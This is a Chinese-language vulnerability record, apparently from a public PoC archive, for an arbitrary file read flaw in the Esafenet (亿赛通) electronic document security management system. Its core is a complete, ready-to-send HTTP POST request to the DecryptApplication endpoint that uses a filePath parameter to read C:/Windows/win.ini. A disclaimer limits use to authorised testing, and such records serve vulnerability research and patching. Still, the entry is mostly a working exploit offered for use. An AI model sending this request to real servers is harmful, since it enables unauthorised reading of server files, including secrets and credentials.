---
title: 亿赛通电子文档安全管理系统 DecryptApplication 任意文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: ''
product: 亿赛通电子文档安全管理系统
published: '2024-02-20'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/5144fd55-557d-4527-84b7-580d675ee089
biupoc_url: https://poc.biu.life/ti/2sz-n5IVV-b2k5hepIEt345Pxzkg-48oxmmPZExAuzjkXnJXwM8vzAMt7DWOkcv5fH0znJkD3VE0e-AXRmUB1Qr6SJyEEqvQR2d4TZEGJ3WBmmnmf2b-ydNrDKQO0gCx-jw1SlGdK9qxGLKdtNs
references: []
---

# 亿赛通电子文档安全管理系统 DecryptApplication 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2sz-n5IVV-b2k5hepIEt345Pxzkg-48oxmmPZExAuzjkXnJXwM8vzAMt7DWOkcv5fH0znJkD3VE0e-AXRmUB1Qr6SJyEEqvQR2d4TZEGJ3WBmmnmf2b-ydNrDKQO0gCx-jw1SlGdK9qxGLKdtNs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：亿赛通电子文档安全管理系统
- **收录日期**：2024-02-20
- **PoC 状态**：Public

## 描述

亿赛通电子文档安全管理系统DecryptApplication 任意文件读取漏洞，可读取服务器任意文件。

## PoC

```http
POST /CDGServer3/client/DecryptApplication;Servicelogin HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

command=ViewUploadFile&filePath=C:/Windows/win.ini&fileName1=1.png&uploadFileId=1
```

独立文件：[`pocs/2024/2024_亿赛通电子文档安全管理系统-decryptapplication-任意文件读取漏洞.http`](../../pocs/2024/2024_亿赛通电子文档安全管理系统-decryptapplication-任意文件读取漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/5144fd55-557d-4527-84b7-580d675ee089
- 无
